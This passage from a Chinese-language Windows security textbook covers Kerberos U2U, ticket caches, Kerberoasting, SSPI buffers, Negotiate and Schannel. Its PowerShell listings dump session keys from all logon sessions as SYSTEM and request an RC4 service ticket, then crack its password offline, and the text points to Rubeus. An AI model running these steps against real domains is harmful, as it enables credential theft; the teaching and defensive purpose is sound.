*代码清单 14-29：继续 U2U 认证*

现在得到的是要发送给服务器的 AP-REQ 消息❶。其 `UseSessionKey` 选项❷表示票据使用 U2U 方式保护；票据中的目标主体为 `bob@mineral.local`❸。这里的会话密钥是 *bob* 的 TGT 会话密钥，不是 *bob* 的账户长期密钥，也不是普通 HTTP/CIFS 等服务 SPN 的密钥。在 代码清单 14-30 中，我们回到服务器端。




```
❶ PS> Update-LsaServerContext -Server $server -Client $client
PS> Use-NtObject($token = Get-LsaAccessToken $server) {
    Get-NtLogonSession $token | Format-Table
}
LogonId           UserName       LogonType SessionId
-------           --------       --------- ---------
❷ 00000000-005CD2EF MINERAL\alice  Network   0
```


*代码清单 14-30：完成 U2U 认证*

我们完成认证 ❶，并查询 Token 对象，结果显示 *alice* 登录成功 ❷。

### 实际示例

让我们通过一些实际示例来演示如何使用本章中的各种命令进行安全研究或系统分析。

#### 查询 Kerberos 票据缓存

LSA 中的 Kerberos 安全包维护与登录会话及其凭据相关联的票据缓存。一个账户可以对应多个登录会话，不能简单将用户名与缓存一一对应。Windows 自带的 klist 可用于查看当前登录会话的票据元数据；原书在代码清单 14-31 中采用 Get-KerberosTicket 查询缓存。




```
❶ PS> Get-KerberosTicket | Select-Object ServiceName, EndTime
ServiceName                                           EndTime
-----------                                           -------
❷ SRV_INST - krbtgt/MINERAL.LOCAL                       3/19 6:12:15 AM
SRV_INST - LDAP/PRIMARYDC.mineral.local/mineral.local 3/19 6:12:15 AM

❸ PS> Get-KerberosTicket | Select-Object -First 1 | Format-KerberosTicket
Ticket Version  : 5
Server Name     : SRV_INST - krbtgt/MINERAL.LOCAL
Realm           : MINERAL.LOCAL
Encryption Type : AES256_CTS_HMAC_SHA1_96
Key Version     : 2
Cipher Text     :
00000000: 10 F5 39 C5 E1 6D BB 59 E0 CF 04 61 F6 2D CF E2
00000010: 94 B3 88 46 DB 69 88 FF F4 F2 8B 52 AD 48 20 9C
00000020: 2D AE A4 02 4B 9E 75 F3 D0 05 23 63 70 31 E4 88
00000030: 4F 3E DD E7 23 DE 4B 7A 0D A9 47 62 90 6E 24 65
--snip--
```


*代码清单 14-31：查询Kerberos票据缓存*

首先查询缓存条目❶，显示 ServiceName（目标服务主体）及 EndTime（当前票据失效时间）。本例中的第一项是面向票据授予服务的 TGT❷，另有一张面向 LDAP 目录服务的票据。缓存顺序不是识别 TGT 的依据，应检查服务主体及领域。票据应在有效期内使用；能否续订还取决于其标志、续订上限及适用策略。

Format-KerberosTicket 可显示缓存票据❸的外层元数据，但不代表已解密票据中的受保护内容。向目标服务进行正常认证还必须提供由相应会话密钥保护的认证器。应用通常通过 SSPI 使用 Kerberos 安全包管理的凭据建立安全上下文，不必自行处理会话密钥。

在本模块的高权限查询路径中，票据对象还可以包含对应的会话密钥。查询当前登录会话的票据元数据，与跨登录会话读取票据及密钥材料，是不同权限级别的操作；代码清单 14-32 通过受信任的 SYSTEM 上下文枚举本机登录会话，并读取其缓存票据和会话密钥。会话密钥属于可直接用于建立认证上下文的敏感凭据，不应写入普通日志、长期保存或传给不受信任的进程。




```
PS> $sess = Get-NtLogonSession
PS> $tickets = Invoke-NtToken -System {Get-KerberosTicket -LogonSession $sess}
PS> $tickets | Select-Object ServiceName, {Format-HexDump $_.SessionKey.Key}
ServiceName                      Format-HexDump $_.SessionKey.Key
-----------                      --------------------------------
SRV_INST - krbtgt/MINERAL.LOCAL  EE 3D D2 F7 6F 5F 7E 06 B6 E2 4E 6C C6 36 59 64
--snip--
```


*代码清单 14-32：提取所有票据和会话密钥*

我们首先获取可传递给`Get-KerberosTicket`的登录会话列表。要查询除调用者之外的任何登录会话的票据，我们需要启用`SeTcbPrivilege`，因此在查询缓存时我们模拟*SYSTEM*用户。

在受控实验中，SYSTEM 上下文可访问其他登录会话的票据缓存，并读取相应会话密钥。下面把密钥格式化为十六进制，仅用于展示票据与会话密钥之间的对应关系。真实系统中不应把密钥输出到终端记录或集中日志；能够读取这些密钥意味着调用者已进入高度敏感的本机安全边界。

##### 补充原理：缓存条目、加密类型和登录状态

查看正常票据缓存时，重点是读懂元数据，而不是仅统计票据数量。Windows 的 klist 文档列出了常见字段；以下为其在本章所述机制中的含义。

| 字段 | 阅读要点 |
| --- | --- |
| LogonID | 本机登录会话的 LUID；不是用户 SID，也不是桌面会话编号 |
| Client | 票据表达的客户端主体及领域 |
| Server | 票据面向的服务主体及领域 |
| KerbTicket Encryption Type | 票据加密部分使用的算法 |
| Session Key Type | 对应票据会话密钥的算法类型，未必与票据加密类型相同 |
| Ticket Flags | KDC 签发的票据属性 |
| Start Time / End Time | 当前票据的有效时间范围 |
| Renew Time | 可续订票据的续订上限；不是当前票据的结束时间 |

票据加密类型与会话密钥类型回答的是两个不同问题：前者说明票据受保护部分采用什么加密方式，后者说明客户端与票据接收方使用哪种会话密钥。不能因为某个缓存条目显示 AES 会话密钥，就认定其票据加密部分一定也是 AES；反之亦然。具体选择受密钥材料、主体配置、KDC 策略和协议实现影响。

此外，票据缓存与已建立的安全上下文并非同一对象。用户组成员身份发生变化、票据刷新或登录会话结束时，缓存、令牌与应用连接可能具有不同生命周期。服务已经建立的安全上下文不会仅因客户端获得新的票据而自动替换。

在排查认证问题时，可将缓存元数据、客户端错误及 KDC 和目标服务器的审核记录结合起来阅读。缓存未出现某张服务票据不必然表示账户无访问权限，也可能是尚未请求、请求失败或使用了不同认证机制。

参考：[Windows klist 文档](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/klist)、[MS-GPSB：Kerberos Policy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-gpsb/0fce5b92-bcc1-4b96-9c2b-56397c3f144f)、[Microsoft：Detect and remediate RC4 usage](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)。

#### 简单的Kerberoasting

与票据缓存交互的一个潜在原因是为了获取用于 Kerberoasting 的票据，这是一种在“银票与 Kerberoasting”旁注框中描述的攻击。然而，您不需要为此攻击查询缓存，因为您可以使用SSPI API找到所有所需信息。让我们通过一个简单示例来理解Kerberoasting过程的工作原理。首先，在代码清单 14-33中，我们查询所有配置了SPN的用户账户。




```
PS> Get-ADUser -Filter {
    ObjectClass -eq 'user'
} -Properties ServicePrincipalName |
Where-Object ServicePrincipalName -ne $null |
Select SamAccountName, ServicePrincipalName
SamAccountName ServicePrincipalName
-------------- --------------------
krbtgt         {kadmin/changepw}
alice          {HTTP/graphite}
sqlserver      {MSSQL/topaz.mineral.local}
```


*代码清单 14-33：检查配置了SPN的用户*

我们看到* krbtgt *用户，以及* alice *仍然具有我们本章前面配置的HTTP/graphite SPN。我们还看到一个SQL服务器的账户，其SPN为MSSQL/topaz.mineral.local。

Kerberoasting 的关键条件是取得一张由目标服务账户长期密钥加密的服务票据，然后离线检验候选密码是否能导出相同密钥。具有 SPN 的用户账户若使用弱密码，风险尤其明显；计算机账户和 gMSA 通常使用自动生成的高熵密码，暴力猜测难度则显著更高。`krbtgt` 虽然也可能具有 SPN，但它不是普通业务服务账户，不能仅因出现在枚举结果中就当作常规 Kerberoasting 目标。本例选择用户型服务账户 `sqlserver`，用于说明票据加密与离线密码猜测之间的关系。首先，为其 SPN 请求服务票据（代码清单 14-34）。




```
PS> $creds = New-LsaCredentialHandle -Package "Kerberos" -UseFlag Outbound
PS> $client = New-LsaClientContext -CredHandle $creds
-Target "MSSQL/topaz.mineral.local"
PS> Format-LsaAuthToken $client
<KerberosV5 KRB_AP_REQ>
Options         : None
<Ticket>
Ticket Version  : 5
Server Name     : SRV_INST - MSSQL/topaz.mineral.local
Realm           : MINERAL.LOCAL
Encryption Type : ARCFOUR_HMAC_MD5
Key Version     : 2
Cipher Text     :
00000000: F3 23 A8 DB C3 64 BE 58 48 7A 4D E1 20 50 E7 B9
00000010: CB CA 17 59 A3 5C 0E 1D 6D 56 F9 B5 5C F5 EE 11
--snip--
```


*代码清单 14-34：获取* sqlserver *用户的服务票据*

现在有了服务票据，可以针对候选密码按该账户对应的 Kerberos 加密类型和密钥派生参数生成候选长期密钥，再尝试验证票据的加密完整性。候选密钥只有在正确时才能通过解密及校验，如代码清单 14-35 所示。下面的示例明确指定 `ARCFOUR_HMAC_MD5`，因此只适用于目标账户和 KDC 仍支持 RC4-HMAC 的旧式场景。




```
PS> $pwds = "ABC!!!!", "SQLRUS", "DBPassw0rd"
PS> foreach($pwd in $pwds) {
    $key = Get-KerberosKey -Password $pwd -KeyType ARCFOUR_HMAC_MD5
-NameType SRV_INST -Principal "MSSQL/topaz.mineral.local@mineral.local"
    $dec_token = Unprotect-LsaAuthToken -Key $key -Token $client.Token
  ❶ if ($dec_token.Ticket.Decrypted) {
        Write-Host "Decrypted ticket with password: $pwd"
        break
    }
}
Decrypted ticket with password: DBPassw0rd
```


*代码清单 14-35：使用一组密码解密票据*

可以通过查询 `Decrypted` 属性❶，判断候选密钥是否成功打开票据并通过完整性校验。本例使用 RC4-HMAC，候选密钥与账户 NT OWF 的关系较直接，因此演示代码较为简单。不能据此认为现代环境中的服务票据都使用 RC4：实际加密类型由服务账户可用密钥、`msDS-SupportedEncryptionTypes`、KDC 策略及系统版本共同决定。AES-SHA1 使用带盐值和迭代参数的 string-to-key 派生，离线猜测成本更高，但并不意味着 AES 票据无法被 Kerberoast。Windows 更新已逐步将 KDC 默认行为转向 AES-SHA1；Windows Server 2025 及后续更新还进一步收紧 RC4 的默认使用。因此，分析真实环境时应以票据中的 `KerbTicket Encryption Type` 和 DC 的 4769 审核事件为准，而不是照搬本例中的 RC4 类型。参见 [Microsoft：Detect and Remediate RC4 Usage in Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)。

为了获得更好的性能，建议使用其他工具，例如由SpecterOps的Will Schroeder最初开发的Rubeus（*https://github.com/GhostPack/Rubeus*）。该工具能够获取票据，并利用它生成哈希，供您输入到诸如John the Ripper（*https://www.openwall.com/john/*）这样的快速密码破解工具中。

### 总结

本章深入介绍了 Windows 域环境中的 Kerberos 第 5 版身份验证。我们从 AS、TGS 和 AP 三类交换入手，分析了预身份验证、TGT、服务票据、认证器及会话密钥的用途，并区分了客户端可解密的 KDC 回复部分与只能由票据接收者打开的加密票据。我们还说明了 Kerberos 认证成功不等于资源授权成功：目标服务仍需验证票据和适用的 PAC 数据，构造 Windows 安全上下文，并依据本地策略和资源安全描述符决定是否允许操作。

随后，我们讨论了 PKINIT、跨域引用票据、PAC 与域间授权边界，以及黄金票据、银票和 Kerberoasting 等风险。PAC 的四类签名（Ticket Signature、Extended KDC Signature、Server Signature 和 KDC Signature）覆盖的数据、密钥持有者及生成顺序各不相同；签名字段存在也不代表每个服务都会执行相同的 PAC 验证路径。服务的 TCB 权限、应用是否继续转发授权数据，以及 Windows 的 PAC 验证更新和策略都会影响验证方式。

本章还介绍了 Kerberos 委派，包括无约束委派、传统约束委派、协议转换和基于资源的约束委派。我们区分了 S4U2self 与 S4U2proxy 的用途，并说明 RBCD 对非可转发 S4U2self 证据票据存在受限例外，但敏感账户不能利用该例外。最后，我们讨论了 U2U 认证如何使用服务端 TGT 会话密钥保护票据，并通过 PowerShell 检查票据缓存、区分票据加密类型与会话密钥类型，以及理解 RC4 与 AES 服务票据在离线密码猜测中的差异。

下一章（也是最后一章）将介绍其他网络身份验证协议，并进一步探讨 SSPI API 的使用方式。

## 15. 协商身份验证及其他安全包

前两章分别讨论 NTLM 和 Kerberos。Windows 还提供其他安全支持提供程序（Security Support Provider，SSP）及安全包，以支持不同的身份验证协议和安全服务。本章介绍其中几种机制，以及应用程序如何通过统一接口使用这些机制。

首先讨论安全支持提供程序接口（Security Support Provider Interface，SSPI）与安全缓冲区的使用方式，再介绍用于选择身份验证机制的 Negotiate 安全包，以及 Schannel、CredSSP 等安全包。后续还将讨论建立网络安全上下文时的其他选项，以及 AppContainer（LowBox）令牌相关的网络身份验证限制。

### 安全缓冲区

SSPI 将应用程序与具体安全协议的实现分离。客户端可以调用 `InitializeSecurityContext`，服务器调用 `AcceptSecurityContext`，根据各自返回的状态及输出缓冲区继续交换协议数据，直到建立安全上下文或发生错误。应用程序负责通过相应传输协议发送需要交换的数据；SSPI 本身不是网络传输协议。不同安全包的交换次数和返回状态可能不同。

![SSPI：客户端与服务端的安全上下文交换](./image/diagrams/sspi-context-exchange.svg)

*补充示意图：示意一般的 SSPI 令牌交换；应用负责传输，安全包决定所需消息和返回状态，协议轮数并不固定。*

用于建立安全上下文、加密或签名的 SSPI 接口可以接收 `SecBuffer` 结构组成的数组，并通过 `SecBufferDesc` 描述这些缓冲区。每个 `SecBuffer` 包含缓冲区类型、长度以及指向数据的指针。原书使用的 PowerShell 模块将其封装为 `SecurityBuffer` 对象，可以通过 `New-LsaSecurityBuffer` 创建用于实验的缓冲区。


```
PS> $buf = New-LsaSecurityBuffer -Type Data -Byte @(0, 1, 2, 3)
```


初始化缓冲区时，可以使用字节数组或字符串作为数据，同时还需要指定缓冲区类型。以下是几种常用的安全缓冲区类型：

Empty  不包含数据；有时用作返回值的占位符

Data  包含已初始化的数据；用于传递和返回数据，例如要加密的消息

Token  包含令牌；用于传递和返回身份验证令牌和签名

PkgParams  包含安全包的其他配置参数

StreamHeader  包含流协议的头部

StreamTrailer  包含流协议的尾部

Stream  包含流协议的数据

Extra  包含安全包生成的额外数据

ChannelBindings  包含通道绑定数据

安全缓冲区既可以用来传入数据，也可以用来接收返回的数据，具体用途取决于所使用的 API 和安全包的要求。如果缓冲区仅用于接收输出，可以在创建时通过 `Size` 参数指定其大小：


```
PS> $buf = New-LsaSecurityBuffer -Type Data -Size 1000
```


有时，传入的缓冲区已经包含初始化数据，不应允许安全包修改其内容。为此，API 定义了两个可以与缓冲区类型组合使用的附加标志：

ReadOnly  缓冲区是只读的，但不属于签名的一部分。

ReadOnlyWithChecksum  缓冲区是只读的，并且应作为签名的一部分。

您可以在创建缓冲区时使用ReadOnly或ReadOnlyWithChecksum参数指定这些附加标志，如下例所示：


```
PS> $buf = New-LsaSecurityBuffer -Type Data -Byte @(0, 1, 2, 3) -ReadOnly
```


不同安全包对这两个只读标志的处理方式并不完全相同。例如，NTLM 不区分二者，始终将只读缓冲区的数据纳入签名计算；Kerberos 则仅在缓冲区带有 `ReadOnlyWithChecksum` 标志时，才将其数据纳入签名计算。

#### 将缓冲区与身份验证上下文一起使用

Update-LsaClientContext和Update-LsaServerContext PowerShell命令使用的SSPI API接受两个安全缓冲区列表：一个用作API的输入，一个用作输出。您可以使用InputBuffer和OutputBuffer参数指定这些缓冲区的列表，如代码清单 15-1所示。




```
❶ PS> $in_buf = New-LsaSecurityBuffer -Type PkgParams -String "AuthParam"
❷ PS> $out_buf = New-LsaSecurityBuffer -Type Data -Size 100
❸ PS> Update-LsaClientContext -Client $client -Token $token -InputBuffer $in_buf
-OutputBuffer $out_buf
PS> $out_buf.Type
Extra

PS> ConvertFrom-LsaSecurityBuffer $out_buf | Out-HexDump
00 11 22 33
```


*代码清单 15-1：在身份验证上下文中使用输入和输出缓冲区*

此清单展示了在身份验证期间使用输入和输出缓冲区的假设情况。（您将在本章中看到实际示例。）此示例假设您已经将客户端身份验证上下文设置为$client，并将服务器身份验证令牌设置为$token。

我们首先创建一个类型为PkgParams的输入缓冲区，包含一个字符串❶。缓冲区的内容取决于您所使用的包；通常，API的文档会告诉您需要指定什么。接下来，我们创建一个类型为Data的输出缓冲区，分配最大缓冲区大小为100字节❷。然后我们更新客户端上下文，传递服务器身份验证令牌以及输入和输出缓冲区❸。

该命令会将令牌作为Token类型缓冲区添加到输入列表的开头，并且还会附加在创建上下文时指定的任何通道绑定。因此，在这种情况下传递的输入缓冲区列表将包含Token缓冲区，后跟PkgParams缓冲区。有时包不希望您包含Token缓冲区；在这种情况下，您可以指定NoToken参数将其从输入列表中排除。

该命令还会自动将新的身份验证令牌的输出Token缓冲区添加到输出列表。如果API调用成功，它会将此缓冲区的内容分配给上下文的Token属性。通常不需要从输出中排除该缓冲区，因此该命令不提供该选项。

调用成功后，我们检查输出缓冲区，该缓冲区已被更新。某些包可能会改变输出缓冲区的类型、大小和内容。例如，在此示例中，类型已从 `Data` 更改为 `Extra`。我们可以使用 `ConvertFrom-LsaSecurityBuffer` 命令将缓冲区转换回字节数组。显示输出表明，我们创建的 100 字节缓冲区现在仅有 4 个有效字节。安全包初始化了这 4 个字节，并相应地更新了结构的长度。

#### 使用缓冲区进行签名和密封

使用 `Buffer` 参数，您可以在调用 `Get-LsaContextSignature` 和 `Test-LsaContextSignature` PowerShell 命令，以及 `Protect-LsaContextMessage` 和 `Unprotect-LsaContextMessage` 时，指定用于签名和密封操作的缓冲区。底层 API 仅接受一个缓冲区列表，用于输入和输出。在 代码清单 15-2 中，我们加密了一个包含附加头部的缓冲区。




```
PS> $header = New-LsaSecurityBuffer -Type Data -Byte @(0, 1, 3, 4)
-ReadOnlyWithChecksum
PS> $data = New-LsaSecurityBuffer -Type Data -String "HELLO"
PS> $sig = Protect-LsaContextMessage -Context $client -Buffer $header, $data
PS> ConvertFrom-LsaSecurityBuffer -Buffer $header | Out-HexDump
00 01 03 04

PS> ConvertFrom-LsaSecurityBuffer -Buffer $data | Out-HexDump
D5 05 4F 40 22 5A 9F F9 49 66

PS> Unprotect-LsaContextMessage -Context $server -Buffer $header, $data
-Signature $sig
PS> ConvertFrom-LsaSecurityBuffer -Buffer $data -AsString
HELLO
```


*代码清单 15-2：使用缓冲区加密消息*

我们首先创建头部缓冲区，并将其标记为只读并带有校验和。通过将其标记为只读，我们确保内容不会被加密，但仍会包含在签名中。接下来，我们从字符串创建数据缓冲区。

然后，我们将缓冲区传递给 `Protect-LsaContextMessage`。此命令返回加密操作的签名，并就地更新加密数据。转储缓冲区时，我们可以看到，即使数据缓冲区已被加密，头部仍然未加密。

我们可以使用 `Unprotect-LsaContextMessage` 以类似于加密缓冲区的方式解密缓冲区：将缓冲区和签名传递给命令。一旦缓冲区被解密，我们可以将其转换回字符串。如果缓冲区的签名无效，命令将抛出错误。

既然您已经了解了如何为 SSPI API 使用安全缓冲区，接下来让我们看看 Negotiate 协议，该协议允许 Windows 根据调用者可用的凭据自动选择最佳的身份验证协议。

### 协商协议

应用不一定预先知道对端可用的身份验证机制。若直接绑定单一安全包，协议兼容性需要由应用自行处理。Negotiate 安全包利用协商机制选择双方及安全策略允许的认证协议，使应用通过统一 SSPI 接口工作。Microsoft 的实现基于 RFC 4178 定义的简单且受保护的 GSS-API 协商机制（Simple and Protected GSS-API Negotiation Mechanism，SPNEGO）。协商并不意味着任何 Kerberos 失败都会无条件改用 NTLM。

要选择协商协议，请在客户端和服务器认证上下文中都使用协商包。客户端认证上下文生成的第一个令牌包含客户端支持的认证协议列表。在其ASN.1结构中，它还可以嵌入客户端倾向于使用的受支持认证协议的第一个认证令牌。例如，它可能嵌入一个NTLM NEGOTIATE令牌。在代码清单 15-3中，我们初始化协商客户端认证上下文。




```
❶ PS> $credout = New-LsaCredentialHandle -Package "Negotiate" -UseFlag Outbound
PS> $client = New-LsaClientContext -CredHandle $credout
PS> Format-LsaAuthToken -Token $client.Token
❷ <SPNEGO Init>
❸ Mechanism List    :
1.3.6.1.4.1.311.2.2.10         - NTLM
1.2.840.48018.1.2.2            - Microsoft Kerberos
1.2.840.113554.1.2.2           - Kerberos
1.3.6.1.4.1.311.2.2.30         - Microsoft Negotiate Extended
❹ <SPNEGO Token>
<NTLM NEGOTIATE>
Flags: Unicode, Oem, RequestTarget, Signing, LMKey, NTLM,...
Domain: MINERAL
Workstation: GRAPHITE
Version: 10.0.18362.15
</SPNEGO Token>
```


*代码清单 15-3：初始化协商客户端认证*

我们指定使用协商安全包的凭据❶，然后像往常一样继续创建上下文。在格式化后的令牌中，我们首先看到 SPNEGO Init，这表明这是一个初始化令牌❷。`mechTypes` 字段列出客户端支持的安全机制，按客户端偏好从高到低排列❸；`mechToken` 字段（如果存在）是发给首选机制的乐观令牌（optimistic mechanism token）。服务器在第一个 SPNEGO 响应中通过 `supportedMech` 指出实际选择的机制；如果选择的不是客户端首选机制，在机制上下文建立后还可能需要交换 `mechListMIC`，以保护最初的机制列表不被中间人篡改。参见 [RFC 4178：SPNEGO](https://www.rfc-editor.org/rfc/rfc4178.html)。

本例没有向 `New-LsaClientContext` 提供 `Target`、SPN 或 UPN，因此客户端没有足够信息按目标服务定位 Kerberos 票据，Negotiate 选择了 NTLM，并把 NTLM NEGOTIATE 作为乐观令牌。不能据此断定 Windows 默认偏好 NTLM。Microsoft Negotiate 在目标信息充分、双方均可使用 Kerberos 且策略允许时，默认选择 Kerberos；只有 Kerberos 无法使用或应用未提供足够信息等条件成立时，才会考虑 NTLM。是否加入域只是影响条件之一，不是充分条件。参见 [Microsoft：Negotiate Security Package](https://learn.microsoft.com/en-us/windows/win32/secauthn/microsoft-negotiate)。

你可能会注意到机制列表包含两种类型的Kerberos。Microsoft Kerberos标识符的存在是由于Windows 2000中的一个错误：标识符中的值113554（十六进制为0x1BB92）被截断为16位，导致值为0xBB92（即48018）。出于向后兼容的原因，微软保留了这个错误，这两个值代表相同的Kerberos认证协议。微软还定义了一个扩展协商协议，即此列表中的第四个机制，但我们在此不做讨论。

受支持的协议列表之后，是一个身份验证令牌❹。本例中，客户端发送的是初始的 NTLM NEGOTIATE 令牌。

服务器认证上下文可以选择其支持的最合适的认证协议。最常见的情况是，它将使用客户端首选协议，这由受支持认证协议列表的排序决定。然而，如果需要，它也可以忽略客户端的偏好，请求不同的认证协议。它将选定的认证协议及任何进一步的认证令牌发送给客户端。此认证交换过程持续进行，直到发生错误或过程完成。代码清单 15-4展示了服务器如何响应客户端的请求。




```
PS> $credin = New-LsaCredentialHandle -Package "Negotiate" -UseFlag Inbound
PS> $server = New-LsaServerContext -CredHandle $credin
PS> Update-LsaServerContext -Server $server -Token $client.Token
PS> Format-LsaAuthToken -Token $server.Token
<SPNEGO Response>
Supported Mech    : 1.3.6.1.4.1.311.2.2.10 - NTLM
State             : Incomplete
<SPNEGO Token>
<NTLM CHALLENGE>
Flags     : Unicode, RequestTarget, Signing, NTLM, LocalCall, AlwaysSign,...
--snip--
```


*代码清单 15-4：在服务器上继续协商认证*

我们首先将客户端认证令牌传递给我们创建的服务器认证上下文。在格式化输出中，我们可以看到这是一个SPNEGO响应，并且服务器已选择使用NTLM。该响应有一个State标志，表明协商当前尚未完成。紧随其后的是认证令牌，正如预期的那样，现在是一个NTLM CHALLENGE令牌。

在代码清单 15-5中，我们完成认证。




```
PS> Update-LsaClientContext -Client $client -Token $server.Token
PS> Format-LsaAuthToken -Token $client.Token
<SPNEGO Response>
State             : Incomplete
<SPNEGO Token>
❶ <NTLM AUTHENTICATE>
Flags      : Unicode, RequestTarget, Signing, NTLM, LocalCall, AlwaysSign,...
--snip--

PS> Update-LsaServerContext -Server $server -Token $client.Token
PS> Format-LsaAuthToken -Token $server.Token
<SPNEGO Response>
❷ State            : Completed

❸ PS> Update-LsaClientContext -Client $client -Token $server.Token
PS> $client.PackageName
NTLM
```


*代码清单 15-5：完成协商认证*

发送的下一个客户端认证令牌是NTLM AUTHENTICATE令牌❶。请注意，受支持认证协议字段不存在。该字段仅在初始服务器令牌中是必需的，在后续令牌中被省略。

在正常的NTLM认证中，认证通常会在此时完成。然而，在协商认证中，客户端的状态被视为“未完成”，直到我们生成最终的服务器令牌并用此令牌更新客户端，随后状态才标记为“已完成”❷。然后，我们可以使用PackageName属性❸查询最终包，结果显示我们协商了NTLM。

在 Negotiate 中使用 Kerberos 时，客户端需要提供足以识别目标服务的信息，并具备适用 Kerberos 凭据。原书示例通过 Target 参数提供目标名称。正常应用服务通常使用 SPN；某些场景也可以使用 UPN 或适当的账户名称。最终选定的机制取决于双方能力、凭据和策略。若选定 Kerberos，协商令牌承载相应的 Kerberos 应用认证数据，而不是 NTLM 的质询—响应消息。

既然我们已经涵盖了Negotiate协议，接下来讨论一些在分析Windows系统时可能遇到的较少见的安全包。

### 较少见的安全包

前面已经介绍了 Windows 中最常用的三个安全包：NTLM、Kerberos 和 Negotiate。Windows 还提供了其他一些安全包，虽然应用程序不一定会直接使用它们，但它们同样承担着重要的功能。下面通过简短的示例介绍这些安全包的用途和工作方式。

#### Schannel 安全包

在互联网上以未加密的形式传输用户凭据等敏感信息，存在安全风险。多种网络协议都可以为网络流量提供加密保护，其中最常用的是*传输层安全协议（Transport Layer Security，TLS）*。它的前身是 Netscape 在 20 世纪 90 年代中期开发的安全套接字层（Secure Sockets Layer，SSL），最初用于保护 HTTP 连接。TLS 的一种变体是*数据报传输层安全协议（Datagram Transport Layer Security，DTLS）*，能够为 UDP 等不可靠传输协议上的数据提供加密保护。

Windows 通过 Schannel 安全包提供 TLS 实现。应用程序可以使用与其他网络身份验证协议相同的 SSPI API 来访问 Schannel。除了为网络流量提供 TLS 或 DTLS 加密保护，Schannel 还支持使用客户端证书向服务器证明客户端的身份。

让我们通过一个简单示例来了解如何使用该包。代码清单 15-6首先设置客户端凭据句柄和客户端身份验证上下文。




```
PS> $credout = New-LsaCredentialHandle -Package "Schannel" -UseFlag Outbound
PS> $name = "NotReallyReal.com"
PS> $client = New-LsaClientContext -CredHandle $credout -Target $name
-RequestAttribute ManualCredValidation
PS> Format-LsaAuthToken -Token $client.Token
SChannel Record 0
Type   : Handshake
Version: 3.3
Data    :
          00 01 02 03 04 05 06 07 08 09 0A 0B 0C 0D 0E 0F  - 0123456789ABCDEF
-----------------------------------------------------------------------------
00000000: 01 00 00 AA 03 03 60 35 C2 44 30 A9 CE C7 8B 81  - ......`5.D0.....
00000010: EB 67 EC F3 9A E3 FD 71 05 70 6C BB 92 19 31 C9  - .g.....q.pl...1.
--snip--
```


*代码清单 15-6：设置安全通道客户端身份验证上下文*

在设置上下文时，你需要指定一个目标名称，通常是服务器的DNS名称。协议使用此目标名称来验证服务器是否具有该名称的有效证书。TLS连接也可以被缓存，因此协议可以检查目标名称是否已有缓存条目。在本例中，名称无关紧要，因为我们指定了 `ManualCredValidation` 请求属性，该属性禁用 Schannel 对服务器证书的自动验证，以便实验可以使用自签名证书。这意味着本例并未验证服务器证书链、名称与信任状态；它只适合隔离实验环境。生产代码必须自行完成等效的证书链和主机名验证，不能因为 TLS 握手成功就认定服务器身份可信。

然后，我们格式化身份验证令牌，它展示了TLS协议的简单记录结构（如图15-1所示）。



![img](./image/03.PART%20III%20THE%20LOCAL%20SECURITY%20AUTHORITY%20AND%20AUTHENTICATION/Figure15-1.webp)

图15-1：TLS记录结构

记录结构包含一个5字节的头部，由记录类型、协议的主次版本和数据长度组成。头部之后是一系列字节，其解释取决于记录类型。在代码清单 15-6中，类型为`Handshake`，这是在连接建立期间用于协商要使用的加密协议、交换证书和传达加密密钥的记录。其版本为3.3，对应TLS 1.2。（协议设计者认为TLS是对SSL 3.0的次要补充，因此仅增加了次版本号。）

在代码清单 15-7中，我们生成一个X.509证书，并完成安全通道身份验证服务器端的设置。




```
PS> $store = "Cert:\CurrentUser\My"
❶ PS> $cert = Get-ChildItem $store | Where-Object Subject -Match $name
PS> if ($null -eq $cert) {
❷     $cert = New-SelfSignedCertificate -DnsName $name -CertStoreLocation $store
}
❸ PS> $server_cred = Get-LsaSchannelCredential -Certificate $cert
PS> $credin = New-LsaCredentialHandle -Package "Schannel" -UseFlag Inbound
-Credential $server_cred
PS> $server = New-LsaServerContext -CredHandle $credin
❹ PS> while(!(Test-LsaContext $client) -and !(Test-LsaContext $server)) {
    Update-LsaServerContext -Server $server -Client $client
    Update-LsaClientContext -Client $client -Server $server
}
```


*代码清单 15-7：初始化安全通道服务器上下文并完成身份验证*

我们首先检查是否有一个证书，其主题名称与创建客户端身份验证上下文时指定的DNS名称匹配❶。PowerShell通过*Cert*驱动器提供程序公开系统的证书存储。在本例中，我们仅检查当前用户的个人证书存储中是否有匹配的证书。

如果证书不存在，我们使用`New-SelfSignedCertificate`命令创建一个新证书，以DNS名称作为主题，并将其存储在当前用户的个人存储中❷。此证书不受TLS证书链信任。你可以将新证书添加到`Cert:\CurrentUser\Root`，这将使其受信任；然而，在本例中，更安全的做法是仅在客户端禁用证书检查。

要使用该证书作为服务器，我们需要创建一组安全通道凭据，指定供服务器使用的证书❸。请注意，证书必须具有关联的私钥供服务器使用。如果你选择的证书没有私钥，这行代码将生成错误。我们可以使用这些凭据创建句柄，并从中创建服务器身份验证上下文。

最后，我们在服务器和客户端认证上下文之间交换令牌，直到认证完成❹。当然，在实际应用中，这个过程会通过网络连接交换令牌，但为了简化起见，我们在这里完全忽略网络。

在开始其他操作之前，我们可以检查协商的安全信息，如代码清单 15-8所示。




```
PS> $client.ConnectionInfo
Protocol      Cipher  Hash    Exchange
--------      ------  ----    --------
TLS1_2_CLIENT AES_256 SHA_384 ECDH_EPHEM

PS> $client.RemoteCertificate
Thumbprint                                Subject
----------                                -------
2AB144A50D93FE86BA45C4A1F17046459D175176  CN=NotReallyReal.com

PS> $server.ConnectionInfo
Protocol      Cipher  Hash    Exchange
--------      ------  ----    --------
TLS1_2_SERVER AES_256 SHA_384 ECDH_EPHEM
```


*代码清单 15-8：检查连接信息*

请注意，`ConnectionInfo`属性返回协商的协议和加密算法。在本例中，我们协商了使用AES256加密算法的TLS 1.2，SHA384用于完整性校验，以及椭圆曲线Diffie-Hellman用于交换临时加密密钥。

我们还可以查询服务器的证书。这应该与我们在服务器凭据中使用的证书匹配。由于我们指定了手动凭据验证，我们可以检查证书是否有效；如果我们没有请求手动验证，握手过程将会生成错误。最后，我们还可以查询服务器的连接信息，以双重确认它与客户端的连接信息相同。

此时，我们已经建立了连接，但尚未向服务器传输任何用户数据字节。代码清单 15-9展示了如何加密和解密通过网络连接发送的应用程序数据。




```
❶ PS> $header = New-LsaSecurityBuffer -Type StreamHeader
